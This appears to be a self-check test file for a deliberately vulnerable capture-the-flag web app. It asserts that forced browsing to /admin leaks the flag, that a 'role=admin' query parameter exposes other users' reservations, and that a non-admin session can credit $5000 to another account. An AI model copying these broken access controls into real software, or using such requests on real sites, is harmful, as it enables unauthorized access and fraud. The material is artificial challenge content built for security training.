// Self-check: forced browsing to /admin, client-side-only protection in the
// bundle, role=admin parameter authz, and unauthorized comp -> impact.
import assert from "node:assert/strict";
import { createClubServer } from "../app/server.js";

const FLAG = "RP{pole-position_k1_selftest}";
const events = [];
const srv = createClubServer({
  getFlag: () => FLAG,
  emitEvent: async (event, evidence) => {
    events.push({ event, evidence });
    return { ok: true, status: 200 };
  },
});
await new Promise((r) => srv.listen(0, "127.0.0.1", r));
const base = `http://127.0.0.1:${srv.address().port}`;
const req = (p, opts = {}) => fetch(base + p, { redirect: "manual", ...opts });
const post = (p, f, cookie) =>
  req(p, {
    method: "POST",
    headers: { "content-type": "application/x-www-form-urlencoded", ...(cookie ? { cookie } : {}) },
    body: new URLSearchParams(f).toString(),
  });

try {
  assert.equal((await req("/health")).status, 200);
  assert.match(await (await req("/static/app.js")).text(), /\/admin\/user\/:id/);

  const login = await post("/login", { email: "guest@example.vc", password: "guest1986" });
  assert.equal(login.status, 302);
  const cookie = login.headers.get("set-cookie").split(";")[0];

  // own view shows only own reservation; role=admin shows others
  const mine = await (await req("/reservations", { headers: { cookie } })).text();
  assert.ok(!mine.includes("Ricardo Diaz"));
  const all = await (await req("/reservations?role=admin", { headers: { cookie } })).text();
  assert.ok(all.includes("Ricardo Diaz") && all.includes("no cameras"));

  // forced browsing: /admin with no session at all
  const admin = await (await req("/admin")).text();
  assert.ok(admin.includes(FLAG), "admin panel should leak the override code");

  // impact: comp from a non-admin session
  assert.equal(events.length, 0);
  const comp = await post("/admin/user/5/comp", { amount: "5000" }, cookie);
  assert.equal(comp.status, 302);
  assert.equal(events.filter((e) => e.event === "impact.proven").length, 1);
  assert.match(await (await req("/account", { headers: { cookie } })).text(), /\$5000/);

  console.log("OK: pole-position self-check passed");
} finally {
  srv.close();
}
